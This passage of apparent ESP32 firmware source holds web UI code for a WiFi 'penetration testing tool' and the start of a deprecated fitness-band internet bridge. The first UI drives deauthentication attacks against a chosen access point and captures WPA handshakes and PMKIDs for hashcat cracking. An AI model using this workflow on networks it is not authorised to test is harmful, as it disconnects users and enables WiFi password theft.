.badge-idle{background:#2a3441;color:#888}
.badge-ok{background:#1a7a4c;color:#fff}
.badge-err{background:#c0392b;color:#fff}
.badge-pmkid{background:#8e44ad;color:#fff;animation:pulse 1.5s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.6}}
.flex{display:flex;gap:8px}
.flex>button{margin:0}
.tag{display:inline-block;padding:1px 6px;border-radius:4px;font-size:.7em;font-weight:600}
.tag-wpa2{background:#2980b9;color:#fff}
.tag-open{background:#3a4734;color:#888}
.tag-eapol{background:#2ecc71;color:#0a0e14}
.tag-mgmt{background:#8e44ad;color:#fff}
.tag-data{background:#2980b9;color:#fff}
.tag-ctrl{background:#7f8c8d;color:#fff}
.pkt-table-wrap{max-height:350px;overflow-y:auto;border:1px solid #2a3441;border-radius:8px;margin-top:8px}
.pkt-row{cursor:pointer}
.pkt-row:hover{background:#1a2330}
.pkt-row.selected{background:#1e3a5f}
.pkt-row.eapol{background:rgba(46,204,113,.08)}
.pkt-row.eapol:hover{background:rgba(46,204,113,.15)}
.log-box{background:#0d1117;border:1px solid #2a3441;border-radius:8px;padding:8px;margin-top:6px;max-height:200px;overflow-y:auto;font-family:'Courier New',monospace;font-size:11px;line-height:1.6}
.log-line{padding:1px 0;border-bottom:1px solid rgba(42,52,65,.3);word-break:break-all}
.log-eapol{color:#2ecc71;font-weight:bold}
.log-mgmt{color:#8ab4f8}
.log-wifi{color:#f39c12}
.log-err{color:#e74c3c}
.log-ok{color:#2ecc71}
.log-sys{color:#95a5a6}
.log-deauth{color:#e74c3c;font-weight:bold}
.log-pmkid{color:#8e44ad;font-weight:bold}
.log-line.latest{background:rgba(46,204,113,.08)}
.mode-tabs{display:flex;gap:4px;margin:6px 0 10px}
.mode-tab{flex:1;padding:10px;border-radius:8px;border:1px solid #2a3441;background:#0d1117;color:#888;cursor:pointer;text-align:center;font-size:13px;font-weight:600;transition:all .15s}
.mode-tab.active{background:#1e3a5f;border-color:#2980b9;color:#fff}
.mode-tab:active{transform:scale(.97)}
.pmkid-box{background:rgba(142,68,173,.1);border:1px solid #8e44ad;border-radius:8px;padding:10px;margin-top:8px;font-family:'Courier New',monospace;font-size:12px;word-break:break-all}
.warn-box{background:rgba(231,76,60,.1);border:1px solid #c0392b;border-radius:8px;padding:10px;margin-top:8px;font-size:12px;color:#e74c3c}
</style></head><body>

<h2>WiFi 渗透测试工具</h2>
<p class=muted>支持多种攻击模式：被动抓包、密码连接抓包、Deauth攻击辅助抓包、PMKID提取。参考 esp32-wifi-penetration-tool 架构。</p>

<div class=card>
<h3>1. WiFi 扫描</h3>
<button class=btn-blue onclick=doScan() id=btnScan>🔍 扫描附近 WiFi</button>
<div id=scanResult style="margin-top:6px"></div>
</div>

<div class=card>
<h3>2. 攻击模式</h3>
<div class=mode-tabs>
<div class="mode-tab active" id=tabConnect onclick=setMode('connect')>🔑 连接抓包</div>
<div class=mode-tab id=tabDeauth onclick=setMode('deauth')>💥 Deauth攻击</div>
<div class=mode-tab id=tabPassive onclick=setMode('passive')>👂 被动监听</div>
</div>

<div id=panelConnect>
<p class=muted>使用已知密码连接目标WiFi，在连接过程中捕获完整的EAPOL 4次握手包。密码正确时捕获完整4帧，密码错误时至少捕获M1+M2。</p>
<label>WiFi 名称 (SSID)</label>
<input id=manualSsid placeholder="输入WiFi名称" autocomplete=off>
<label>WiFi 密码</label>
<input id=manualPwd type=password placeholder="输入WiFi密码" autocomplete=off>
<div class=flex style="margin-top:6px">
<button class=btn-blue onclick=connectWifi() id=btnConnect>🔗 仅连接测试</button>
</div>
<div id=connectStatus style="margin-top:6px"></div>
</div>

<div id=panelDeauth style=display:none>
<p class=muted>发送Deauth认证帧强制已连接的客户端断开重连，从而在重连过程中捕获握手包。适合不知道密码但想抓取握手包的场景。</p>
<div class=warn-box>⚠️ Deauth攻击可能违反当地法律法规，仅限授权测试使用。</div>
<label>攻击目标</label>
<div id=deauthTarget class=muted>请先从扫描结果选择目标AP</div>
<div class=flex style="margin-top:6px">
<button class=btn-danger onclick=startDeauth2() id=btnDeauthStart disabled>💥 启动Deauth攻击</button>
<button class=btn-warn onclick=stopDeauth2() id=btnDeauthStop style=display:none>⏹ 停止Deauth</button>
</div>
<p class=muted id=deauthInfo style="margin-top:6px"></p>
</div>

<div id=panelPassive style=display:none>
<p class=muted>不做任何操作，只监听信道。等待客户端自然重连时捕获握手包。成功率低但最隐蔽。</p>
</div>
</div>

<div class=card>
<h3>3. 抓包设置</h3>
<div id=targetInfo class=muted style="margin-bottom:6px">请先扫描并选择目标WiFi</div>
<label>超时时间</label>
<select id=timeout onchange=onTimeoutChange()>
<option value=15>15秒</option>
<option value=30 selected>30秒</option>
<option value=60>60秒</option>
<option value=90>90秒</option>
<option value=120>120秒</option>
<option value=180>180秒</option>
<option value=240>240秒</option>
<option value=300>300秒(5分钟)</option>
<option value=600>600秒(10分钟)</option>
<option value=1200>1200秒(20分钟)</option>
<option value=1800>1800秒(30分钟)</option>
<option value=3600>3600秒(1小时)</option>
<option value=7200>7200秒(2小时)</option>
<option value=-1>永不停止</option>
<option value=0>自定义...</option>
</select>
<div class=flex style="margin-top:6px">
<button class=btn-warn onclick=startCapture2() id=btnCapture disabled>📡 开始抓包</button>
<button class=btn-danger onclick=stopCapture2() id=btnStop style=display:none>⏹ 停止抓包</button>
</div>
</div>

<div class=card id=statusCard style=display:none>
<h3>抓包状态</h3>
<div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap">
<span class="badge badge-idle" id=statusBadge>等待中</span>
<span class=muted id=wifiConnInfo></span>
<span class=muted id=deauthConnInfo></span>
</div>
<div class=progress style="margin-top:8px"><div class=progress-bar id=progressBar style=width:0></div></div>
<p class=muted id=statusText>未开始</p>
<div id=pmkidResult style=display:none>
<h4 style="color:#8e44ad">✨ PMKID 已捕获！</h4>
<div class=pmkid-box id=pmkidData></div>
<p class=muted style="margin-top:6px">PMKID可直接用于hashcat破解，无需完整4次握手。</p>
</div>
<div id=downloadCard style=display:none;margin-top:8px>
<button class=btn-blue onclick=downloadPcap()>💾 下载 PCAP 文件</button>
</div>
</div>

<div class=card id=packetCard style=display:none>
<h3>📋 数据包列表 <span class=muted id=pktCount></span></h3>
<p class=muted style="margin-bottom:4px">所有捕获的WiFi帧（管理帧/数据帧/控制帧），类似Wireshark</p>
<div class=pkt-table-wrap>
<table id=pktTable>
<tr><th>No.</th><th>时间</th><th>源地址</th><th>目标地址</th><th>协议</th><th>RSSI</th><th>长度</th><th>信息</th></tr>
<tbody id=pktBody></tbody>
</table>
</div>
</div>

<div class=card id=logCard style=display:none>
<h3>📝 事件日志</h3>
<div class=log-box id=logBox></div>
</div>

<div class=card style="border:1px solid #e67e22">
<h3 style="color:#e67e22">切换项目</h3>
<div class=flex>
<button class=btn-blue onclick=switchProj(1)>项目1</button>
<button class=btn-blue onclick=switchProj(2)>项目2</button>
<button class=btn-blue onclick=switchProj(4)>项目4(废弃)</button>
<button class=btn-blue onclick=switchProj(5)>项目5</button>
<button class=btn-orange onclick=switchProj(6)>空中升级</button>
</div>
</div>

<div class=card style="text-align:center;margin-top:12px;padding:16px">
<h3>关于作者</h3>
<p style="margin:4px 0">作者：xiazixua</p>
<p style="margin:4px 0"><a href="https://m.bilibili.com/space/2132666053" target="_blank" style="color:#58a5ff;text-decoration:underline">B站主页</a> | <a href="https://www.coolapk.com/u/21850863?from=qr" target="_blank" style="color:#58a5ff;text-decoration:underline">酷安主页</a></p>
</div>

<script>
var selSsid='',selBssid='',selCh=0,selEnc=0;
var pollTimer=null,wifiPollTimer=null,pktTimer=null;
var lastLogCount=0,lastPktCount=0,lastPktTotal=0;
var currentMode='connect'; // connect | deauth | passive

async function api(path,opt){
  try{let r=await fetch(path,opt);let t=await r.text();try{return JSON.parse(t)}catch(e){return{ok:false,error:'无效响应: '+t.substring(0,200)}}}catch(e){return{ok:false,error:String(e)}}
}

// ===== 模式切换 =====
function setMode(mode){
  currentMode=mode;
  ['connect','deauth','passive'].forEach(function(m){
    document.getElementById('tab'+m.charAt(0).toUpperCase()+m.slice(1)).classList.toggle('active', m===mode);
    document.getElementById('panel'+m.charAt(0).toUpperCase()+m.slice(1)).style.display = m===mode?'block':'none';
  });
  updateCaptureButton();
}

function updateCaptureButton(){
  var canCapture=selSsid.length>0;
  document.getElementById('btnCapture').disabled=!canCapture;
  document.getElementById('btnDeauthStart').disabled=!selBssid;
  document.getElementById('deauthTarget').textContent=selSsid?selSsid+' (ch'+selCh+')':'请先从扫描结果选择目标AP';
}

// ===== WiFi扫描 =====
function doScan(){
  document.getElementById('btnScan').disabled=true;
  document.getElementById('scanResult').innerHTML='<p class=muted>⏳ 正在扫描...</p>';
  api('/p3/scan?start=1').then(d=>{if(d.status==202||d.scanning){setTimeout(pollScan,700);return}if(!d.ok){document.getElementById('scanResult').innerHTML='<p style="color:#e74c3c">扫描失败: '+(d.error||'')+'</p>';document.getElementById('btnScan').disabled=false}});
}
function pollScan(){
  api('/p3/scan').then(d=>{
    if(!d.ok){document.getElementById('scanResult').innerHTML='<p style="color:#e74c3c">扫描失败</p>';document.getElementById('btnScan').disabled=false;return}
    if(d.scanning){setTimeout(pollScan,700);return}
    document.getElementById('btnScan').disabled=false;
    if(!d.ready){document.getElementById('scanResult').innerHTML='<p class=muted>扫描未完成</p>';return}
    var encMap={0:'OPEN',1:'WEP',2:'WPA',3:'WPA2',4:'WPA/PSK',5:'WPA2/PSK',6:'WPA2/3',7:'WPA3'};
    var h='<table><tr><th>SSID</th><th>RSSI</th><th>CH</th><th>加密</th><th></th></tr>';
    (d.networks||[]).forEach(n=>{var enc=encMap[n.encryption]||'?';var tc=enc.indexOf('WPA')>=0?'tag-wpa2':'tag-open';var s=n.ssid.replace(/"/g,'&quot;').replace(/'/g,"\\'");h+='<tr class=ap-row onclick=selAp("'+s+'","'+n.bssid+'",'+n.channel+','+n.encryption+')><td>'+n.ssid+'</td><td>'+n.rssi+'</td><td>'+n.channel+'</td><td><span class="tag '+tc+'">'+enc+'</span></td><td style="color:#8ab4f8">选择</td></tr>'});
    h+='</table>';if(!d.networks||!d.networks.length)h='<p class=muted>未找到WiFi</p>';
    document.getElementById('scanResult').innerHTML=h;
  });
}
function selAp(ssid,bssid,ch,enc){
  selSsid=ssid;selBssid=bssid;selCh=ch;selEnc=enc;
  document.getElementById('manualSsid').value=ssid;
  document.getElementById('targetInfo').textContent='目标: '+ssid+' | BSSID: '+bssid+' | CH: '+ch;
  updateCaptureButton();
}

// ===== 超时自定义 =====
function onTimeoutChange(){
  var sel=document.getElementById('timeout');
  if(sel.value==='0'){
    var input=prompt('请输入超时时间（秒）：\n输入0表示永不停止');
    if(input===null){sel.value='30';return}
    var sec=parseInt(input);
    if(isNaN(sec)||sec<0){alert('请输入有效的正整数');sel.value='30';return}
    if(sec===0){sel.value='-1';return}
    var opt=document.createElement('option');opt.value=sec;opt.textContent=sec+'秒(自定义)';opt.selected=true;sel.appendChild(opt);
  }
}

// ===== WiFi连接测试 =====
function connectWifi(){
  var ssid=document.getElementById('manualSsid').value.trim(),pwd=document.getElementById('manualPwd').value;
  if(!ssid){alert('请输入WiFi名称');return}
  var btn=document.getElementById('btnConnect');btn.disabled=true;btn.textContent='⏳ 连接中...';
  document.getElementById('connectStatus').innerHTML='<span class="badge badge-running">连接中</span> '+ssid;
  var url='/p3/connect?ssid='+encodeURIComponent(ssid)+'&password='+encodeURIComponent(pwd);
  if(selCh>0)url+='&channel='+selCh+'&bssid='+selBssid;
  api(url).then(d=>{if(d&&d.ok){wifiPollTimer=setTimeout(pollWifiStatus,1000)}else{btn.disabled=false;btn.textContent='🔗 仅连接测试';document.getElementById('connectStatus').innerHTML='<span class="badge badge-err">失败</span> '+(d.error||'')}});
}
function pollWifiStatus(){
  api('/p3/wifi_status').then(d=>{
    if(!d)return;var btn=document.getElementById('btnConnect'),st=document.getElementById('connectStatus');
    if(d.connecting){st.innerHTML='<span class="badge badge-running">连接中</span> '+d.ssid+'...';wifiPollTimer=setTimeout(pollWifiStatus,1000);return}
    btn.disabled=false;btn.textContent='🔗 仅连接测试';
    if(d.connected)st.innerHTML='<span class="badge badge-ok">已连接</span> '+d.ssid+(d.ip?' ('+d.ip+')':'');
    else st.innerHTML='<span class="badge badge-err">失败</span> '+(d.error||'连接失败');
  });
}

// ===== Deauth控制 =====
function startDeauth2(){
  if(!selBssid){alert('请先选择目标AP');return}
  var url='/p3/deauth_start?bssid='+selBssid+'&channel='+selCh;
  api(url).then(d=>{
    if(d&&d.ok){
      document.getElementById('btnDeauthStart').style.display='none';
      document.getElementById('btnDeauthStop').style.display='block';
      document.getElementById('deauthInfo').innerHTML='<span class="badge badge-running">Deauth攻击中</span> 已发送 0 帧';
    }else{alert('启动失败: '+(d.error||''))}
  });
}
function stopDeauth2(){
  api('/p3/deauth_stop').then(d=>{
    document.getElementById('btnDeauthStart').style.display='block';
    document.getElementById('btnDeauthStop').style.display='none';
    if(d)document.getElementById('deauthInfo').textContent='已停止，共发送 '+(d.deauthSent||0)+' 帧';
  });
}

// ===== 日志渲染 =====
function renderLogs(logs){
  if(!logs||!logs.length)return;
  if(logs.length===lastLogCount)return;
  var box=document.getElementById('logBox'),isNew=logs.length>lastLogCount;
  var html='';
  logs.forEach(function(msg,i){
    var cls='log-line',lc='log-sys',lower=msg.toLowerCase();
    if(lower.indexOf('pmkid')>=0)lc='log-pmkid';
    else if(lower.indexOf('eapol')>=0)lc='log-eapol';
    else if(lower.indexOf('deauth')>=0)lc='log-deauth';
    else if(lower.indexOf('管理帧')>=0||lower.indexOf('auth')>=0||lower.indexOf('assoc')>=0)lc='log-mgmt';
    else if(lower.indexOf('wifi')>=0||lower.indexOf('连接')>=0)lc='log-wifi';
    else if(lower.indexOf('失败')>=0||lower.indexOf('断开')>=0||lower.indexOf('满')>=0)lc='log-err';
    else if(lower.indexOf('开始')>=0||lower.indexOf('启用')>=0)lc='log-ok';
    if(i===logs.length-1&&isNew)cls+=' latest';
    html+='<div class="'+cls+'"><span class="'+lc+'">'+escHtml(msg)+'</span></div>';
  });
  box.innerHTML=html;lastLogCount=logs.length;box.scrollTop=box.scrollHeight;
}
function escHtml(s){return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;')}

// ===== 数据包列表 =====
function renderPackets(d){
  if(!d||!d.packets)return;
  if(d.packets.length===lastPktCount&&d.total===lastPktTotal)return;
  lastPktCount=d.packets.length;lastPktTotal=d.total;
  document.getElementById('pktCount').textContent='('+d.total+'帧)';
  var tbody=document.getElementById('pktBody');
  var html='';
  d.packets.forEach(function(p){
    var startTime=window._captureStartTime||0;
    var tSec=((p.ts-startTime)/1000).toFixed(3);
    var proto=p.protocol||'';
    var protoClass=proto.indexOf('EAPOL')>=0?'tag-eapol':(p.type===0)?'tag-mgmt':(p.type===2)?'tag-data':'tag-ctrl';
    var rowClass=proto.indexOf('EAPOL')>=0?'pkt-row eapol':'pkt-row';
    html+='<tr class="'+rowClass+'"><td>'+p.no+'</td><td>'+tSec+'</td><td style="font-family:monospace;font-size:11px">'+p.src+'</td><td style="font-family:monospace;font-size:11px">'+p.dst+'</td><td><span class="tag '+protoClass+'">'+proto+'</span></td><td>'+p.rssi+'</td><td>'+p.len+'</td><td style="font-size:11px;white-space:normal;word-break:break-all">'+escHtml(p.info||'')+'</td></tr>';
  });
  tbody.innerHTML=html;
  var wrap=document.querySelector('.pkt-table-wrap');
  if(wrap)wrap.scrollTop=wrap.scrollHeight;
}

// ===== 开始抓包 =====
function startCapture2(){
  var ssid=document.getElementById('manualSsid').value.trim()||selSsid;
  if(!ssid){alert('请输入或选择WiFi名称');return}
  selSsid=ssid;
  var to=document.getElementById('timeout').value;
  document.getElementById('btnCapture').style.display='none';
  document.getElementById('btnStop').style.display='block';
  document.getElementById('statusCard').style.display='block';
  document.getElementById('packetCard').style.display='block';
  document.getElementById('logCard').style.display='block';
  document.getElementById('downloadCard').style.display='none';
  document.getElementById('pmkidResult').style.display='none';
  lastLogCount=0;lastPktCount=0;lastPktTotal=0;
  document.getElementById('logBox').innerHTML='';
  document.getElementById('pktBody').innerHTML='';

  var url='/p3/start?ssid='+encodeURIComponent(ssid)+'&channel='+(selCh||1)+'&timeout='+to;
  if(selBssid)url+='&bssid='+selBssid;

  if(currentMode==='connect'){
    var pwd=document.getElementById('manualPwd').value;
    if(!pwd){if(!confirm('未输入密码，将使用空密码尝试连接。是否继续？')){document.getElementById('btnCapture').style.display='block';document.getElementById('btnStop').style.display='none';return}}
    url+='&password='+encodeURIComponent(pwd);
  }
  // passive模式: 不发密码，只监听
  // deauth模式: 先开抓包再开deauth

  api(url).then(d=>{
    if(d&&d.ok){
      window._captureStartTime=d.startMs||Date.now();
      pollStatus();pollPackets();
      // 如果是deauth模式，自动启动deauth
      if(currentMode==='deauth'){startDeauth2()}
    }else{
      alert('启动失败: '+(d.error||''));
      document.getElementById('btnCapture').style.display='block';
      document.getElementById('btnStop').style.display='none';
      document.getElementById('statusCard').style.display='none';
      document.getElementById('packetCard').style.display='none';
      document.getElementById('logCard').style.display='none';
    }
  });
}

function stopCapture2(){
  // 同时停止deauth
  if(currentMode==='deauth'){stopDeauth2()}
  api('/p3/stop').then(()=>{pollStatus();pollPackets()});
}

function pollStatus(){
  api('/p3/status').then(d=>{
    if(!d)return;
    var badge=document.getElementById('statusBadge'),text=document.getElementById('statusText'),bar=document.getElementById('progressBar'),wInfo=document.getElementById('wifiConnInfo'),dInfo=document.getElementById('deauthConnInfo');
    renderLogs(d.logs||[]);
    // PMKID结果
    if(d.pmkidFound){
      document.getElementById('pmkidResult').style.display='block';
      var pmkidBox=document.getElementById('pmkidData');
      pmkidBox.innerHTML='<b>PMKID:</b> '+d.pmkid+'<br><b>AP MAC:</b> '+d.pmkidAp+'<br><b>STA MAC:</b> '+d.pmkidSta;
    }
    // Deauth状态
    if(d.deauthRunning){
      dInfo.innerHTML='<span class="badge badge-err" style="font-size:.65em">Deauth: '+d.deauthSent+'帧</span>';
    }else{
      dInfo.textContent='';
    }
    if(d.running){
      badge.className='badge badge-running';badge.textContent='抓取中';
      var elapsed=Math.floor((Date.now()-d.startMs)/1000);
      if(d.timeout===4294967295||d.timeout>1000000){
        bar.style.width='100%';bar.style.background='linear-gradient(90deg,#2980b9,#8e44ad)';
        text.textContent='已抓 '+d.frames+' EAPOL帧 | '+elapsed+'秒 | PCAP '+d.pcapSize+' bytes (永不停止)';
      }else{
        var pct=Math.min(100,elapsed/d.timeout*100);
        bar.style.width=pct+'%';bar.style.background='linear-gradient(90deg,#1a7a4c,#2ecc71)';
        text.textContent='已抓 '+d.frames+' EAPOL帧 | '+elapsed+'/'+d.timeout+'秒 | PCAP '+d.pcapSize+' bytes';
      }
      var ws=d.wifiConnected?'<span class="badge badge-ok" style="font-size:.65em">WiFi已连</span>':d.wifiConnecting?'<span class="badge badge-running" style="font-size:.65em">WiFi连接中</span>':'';
      wInfo.innerHTML=ws;if(d.wifiError)wInfo.innerHTML+='<span style="color:#e74c3c;font-size:.75em"> '+d.wifiError+'</span>';
      if(d.frames>0){document.getElementById('downloadCard').style.display='block'}
      pollTimer=setTimeout(pollStatus,500);
    }else{
      badge.className='badge badge-done';badge.textContent='完成';bar.style.width='100%';
      var fc=d.frames;text.textContent='共抓取 '+fc+' EAPOL帧 | PCAP '+d.pcapSize+' bytes'+(fc>0?' ✓':'（未抓到握手包）');
      wInfo.textContent='';dInfo.textContent='';
      document.getElementById('btnCapture').style.display='block';
      document.getElementById('btnStop').style.display='none';
      if(fc>0){document.getElementById('downloadCard').style.display='block'}
      setTimeout(pollPackets,300);
    }
  });
}

function pollPackets(){
  api('/p3/packets').then(d=>{if(d)renderPackets(d)});
  if(document.getElementById('statusCard').style.display!=='none'){
    var badge=document.getElementById('statusBadge');
    if(badge&&badge.className.indexOf('running')>=0){
      pktTimer=setTimeout(pollPackets,800);
    }
  }
}

function downloadPcap(){window.location.href='/p3/download'}

function switchProj(t){
  var names={1:'项目1（手表网关）',2:'项目2（BLE广播）',3:'项目3（WiFi抓包）',4:'项目4（手环上网·废弃）',5:'项目5（网络测速）',6:'空中升级'};
  if(!confirm('确定切换到'+names[t]+'吗？设备将重启。'))return;
  api('/setup/project/switch?target='+t,{method:'POST'}).then(d=>{if(d.ok)document.body.innerHTML='<div style="text-align:center;padding:40px"><h2>🔄 正在切换...</h2><p>设备重启中，请等待约15秒后重新连接WiFi热点</p></div>';else alert('切换失败:'+(d.error||''))});
}
</script>
</body></html>
)HTML3";

const char kProject4WebUi[] PROGMEM = R"HTML4(
<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>手环上网桥接</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:system-ui,-apple-system,sans-serif;background:#0a0e14;color:#e0e8f0;max-width:800px;margin:0 auto;padding:12px}
.card{background:#131820;border:1px solid #2a3441;border-radius:12px;padding:14px;margin:10px 0}
h2{margin:0 0 6px;font-size:1.3em;color:#58a5ff}
h3{margin:0 0 8px;font-size:1.05em;color:#8ab4f8}
h4{margin:10px 0 4px;font-size:.95em;color:#58a5ff}
.muted{opacity:.65;font-size:.85em;line-height:1.5}
button{width:100%;padding:12px;margin:4px 0;border-radius:10px;border:1px solid #3a4734;background:#1a7a4c;color:#fff;cursor:pointer;font-size:14px;font-weight:600;transition:all .15s}
button:active{transform:scale(.97)}
button:disabled{opacity:.45;cursor:not-allowed}
.btn-danger{background:#c0392b;border-color:#922b21}
.btn-blue{background:#2980b9;border-color:#1f6391}
.btn-warn{background:#e67e22;border-color:#c0651a}
.btn-purple{background:#8e44ad;border-color:#6c3483}
.btn-gray{background:#3a4734;border-color:#2a3441}
input,select{width:100%;padding:11px;margin:4px 0;border-radius:8px;border:1px solid #3a4734;background:#0d1117;color:#e0e8f0;font-size:14px}
input:focus,select:focus{border-color:#2980b9;outline:none}
label{display:block;font-size:.85em;opacity:.8;margin:6px 0 2px}
.flex{display:flex;gap:8px}
.flex>button{margin:0}
.status-box{background:#0d1117;border:1px solid #2a3441;border-radius:8px;padding:10px;margin-top:6px;font-size:12px;line-height:1.6}
.badge{display:inline-block;padding:2px 8px;border-radius:10px;font-size:.7em;font-weight:700}
.badge-on{background:#1a7a4c;color:#fff}
.badge-off{background:#2a3441;color:#888}
.badge-run{background:#e67e22;color:#fff;animation:pulse 1.5s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.6}}
.device-list{max-height:250px;overflow-y:auto;border:1px solid #2a3441;border-radius:8px;margin-top:6px}
.device-item{padding:10px;border-bottom:1px solid #2a3441;cursor:pointer;transition:background .1s}
.device-item:hover{background:#1a2330}
.device-item.selected{background:#1e3a5f}
.device-name{font-weight:600;font-size:13px}
.device-meta{font-size:.75em;opacity:.7;margin-top:2px}
.switch-btn{background:#2a3441;border-color:#1a2330}
</style></head><body>

<h2>小米手环上网桥接 <span style="color:#e74c3c;font-size:.6em;vertical-align:middle">(废弃，不可使用)</span></h2>
<p class=muted style="color:#e74c3c">⚠️ 本项目已废弃，功能不可使用。请切换到其他项目。<br>通过 WiFi 连接互联网，蓝牙连接手环，为手环上的快应用提供 HTTP 代理。<br>基于 FetchBridge 协议（v1 兼容模式）。</p>

<div class=card>
<h3>1. WiFi 连接（上网通道）</h3>
<button class=btn-blue onclick=scanWifi() id=btnWifiScan>🔍 扫描 WiFi</button>
<div id=wifiScanResult style="margin-top:6px"></div>
<label>WiFi 名称 (SSID)</label>
<input id=wifiSsid placeholder="输入或选择 WiFi 名称" autocomplete=off>
<label>WiFi 密码</label>
<input id=wifiPass type=password placeholder="输入 WiFi 密码" autocomplete=off>
<button class=btn-blue onclick=connectWifi() id=btnWifiConnect style="margin-top:6px">🔗 连接 WiFi</button>
<div id=wifiStatus class=status-box>未连接</div>
</div>

<div class=card>
<h3>2. 蓝牙连接（手环通道）</h3>
<button class=btn-purple onclick=scanBt() id=btnBtScan>🔍 扫描蓝牙设备</button>
<div id=btScanResult style="margin-top:6px"></div>
<label>手环蓝牙地址</label>
<input id=btAddr placeholder="点击上方设备选择，或手动输入" autocomplete=off>
<label>设备名称（可选）</label>
<input id=btName placeholder="设备名称" autocomplete=off>
<label>手环密钥 (Key)</label>
<input id=btKey placeholder="手环的 AuthKey（32位十六进制）" autocomplete=off>
<div style="display:flex;gap:6px;margin-top:6px">
<button class=btn-purple onclick=connectBt() id=btnBtConnect style="flex:1">🔗 连接手环</button>
<button class=btn-blue onclick=testBt() id=btnBtTest style="flex:1">🧪 测试连接</button>
</div>
<div id=btStatus class=status-box>未连接</div>
</div>

<div class=card style="border:1px solid #1a7a4c">
<h3 style="color:#2ecc71">3. 确认保存</h3>
<p class=muted>点击下方按钮保存 WiFi 凭据和蓝牙连接配置。<b>不会重启设备</b>，保存后可直接填写包名开始上网。</p>
<button onclick=confirmSave() id=btnConfirm style="background:#1a7a4c;border-color:#15803d">✅ 确认保存（不重启）</button>
<div id=confirmStatus class=status-box></div>
</div>

<div class=card style="border:1px solid #e67e22">
<h3 style="color:#e67e22">4. 快应用包名与上网控制</h3>
<p class=muted>填写手环上要联网的快应用包名，点击「开始」即可上网。点击「停止」后可更换包名再次开始。</p>
<label>快应用包名</label>
<input id=packageName placeholder="例如：com.example.app" autocomplete=off>
<div class=flex style="margin-top:6px">
<button class=btn-warn onclick=startProxy() id=btnStart>▶ 开始上网</button>
<button class=btn-danger onclick=stopProxy() id=btnStop>⏹ 停止</button>
</div>
<div id=proxyStatus class=status-box>代理未运行</div>
</div>

<div class=card>
<h3>运行状态</h3>
<div id=fullStatus class=status-box>加载中...</div>
</div>

<div class=card style="border:1px solid #e67e22">
<h3 style="color:#e67e22">切换项目</h3>
<div class=flex>
<button class=btn-blue onclick=switchProj(1)>项目1</button>
<button class=btn-blue onclick=switchProj(2)>项目2</button>
<button class=btn-blue onclick=switchProj(3)>项目3</button>
<button class=btn-blue onclick=switchProj(5)>项目5</button>
<button class=btn-orange onclick=switchProj(6)>空中升级</button>
</div>
</div>

<div class=card style="text-align:center;margin-top:12px;padding:16px">
<h3>关于作者</h3>
<p style="margin:4px 0">作者：xiazixua</p>
<p style="margin:4px 0"><a href="https://m.bilibili.com/space/2132666053" target="_blank" style="color:#58a5ff;text-decoration:underline">B站主页</a> | <a href="https://www.coolapk.com/u/21850863?from=qr" target="_blank" style="color:#58a5ff;text-decoration:underline">酷安主页</a></p>
</div>

<script>
async function api(path,opt={}){try{let r=await fetch(path,opt);let t=await r.text();try{return JSON.parse(t)}catch(e){return{ok:false,error:t}}}catch(e){return{ok:false,error:String(e)}}}
function esc(s){return String(s||'').replace(/&/g,'&amp;').replace(/</g,'&lt;')}

let wifiPolling=false, btPolling=false, statusTimer=null;

async function scanWifi(){
  document.getElementById('wifiScanResult').textContent='正在扫描...';
  document.getElementById('btnWifiScan').disabled=true;
  let d=await api('/p4/wifi/scan?start=1');
  if(!d.ok){document.getElementById('wifiScanResult').innerHTML='<span style="color:#e74c3c">扫描失败：'+esc(d.error)+'</span>';document.getElementById('btnWifiScan').disabled=false;return}
  wifiPolling=true;
  pollWifi();
}
async function pollWifi(){
  if(!wifiPolling)return;
  let d=await api('/p4/wifi/scan');
  if(!d.ok){wifiPolling=false;document.getElementById('wifiScanResult').innerHTML='<span style="color:#e74c3c">扫描失败</span>';document.getElementById('btnWifiScan').disabled=false;return}
  if(d.scanning){setTimeout(pollWifi,700);return}
  wifiPolling=false;
  document.getElementById('btnWifiScan').disabled=false;
  let box=document.getElementById('wifiScanResult');
  if(!d.ready||!d.networks||d.networks.length===0){box.innerHTML='<span class=muted>未发现WiFi网络</span>';return}
  let html='<div class=device-list>';
  for(let n of d.networks){html+=`<div class=device-item onclick="chooseWifi('${esc(n.ssid).replace(/'/g,"\\'")}')"><div class=device-name>${esc(n.ssid)}</div><div class=device-meta>${n.rssi} dBm · ${n.secure?'加密':'开放'}</div></div>`}
  html+='</div>';
  box.innerHTML=html;
}
function chooseWifi(name){document.getElementById('wifiSsid').value=name;document.getElementById('wifiPass').focus();document.getElementById('wifiScanResult').innerHTML='<span class=muted>已选择：'+esc(name)+'</span>'}

async function connectWifi(){
  let ssid=document.getElementById('wifiSsid').value.trim();
  let pass=document.getElementById('wifiPass').value;
  if(!ssid){alert('请输入WiFi名称');return}
  document.getElementById('wifiStatus').textContent='正在连接 '+ssid+' ...';
  document.getElementById('btnWifiConnect').disabled=true;
  let d=await api('/p4/wifi/connect?ssid='+encodeURIComponent(ssid)+'&password='+encodeURIComponent(pass));
  if(!d.ok){document.getElementById('wifiStatus').innerHTML='<span style="color:#e74c3c">连接失败：'+esc(d.error)+'</span>';document.getElementById('btnWifiConnect').disabled=false;return}
  setTimeout(pollWifiStatus,1000);
}
async function pollWifiStatus(){
  let d=await api('/p4/wifi/status');
  if(!d.ok)return;
  let s=document.getElementById('wifiStatus');
  let btn=document.getElementById('btnWifiConnect');
  if(d.connecting){s.innerHTML='⏳ 正在连接 '+esc(d.ssid)+' ...';btn.disabled=true;setTimeout(pollWifiStatus,1500);return}
  if(d.connected){s.innerHTML='✅ WiFi已连接<br>SSID: '+esc(d.ssid)+'<br>IP: '+esc(d.ip);btn.disabled=false;}
  else{s.innerHTML='❌ 连接失败：'+esc(d.error||'未知原因')+'<br><span style="font-size:.85em;opacity:.7">请检查WiFi名称和密码是否正确</span>';btn.disabled=false;}
}

async function scanBt(){
  document.getElementById('btScanResult').textContent='正在扫描...（约8秒）';
  document.getElementById('btnBtScan').disabled=true;
  let d=await api('/p4/bt/scan?start=1');
  if(!d.ok){document.getElementById('btScanResult').innerHTML='<span style="color:#e74c3c">扫描失败：'+esc(d.error)+'</span>';document.getElementById('btnBtScan').disabled=false;return}
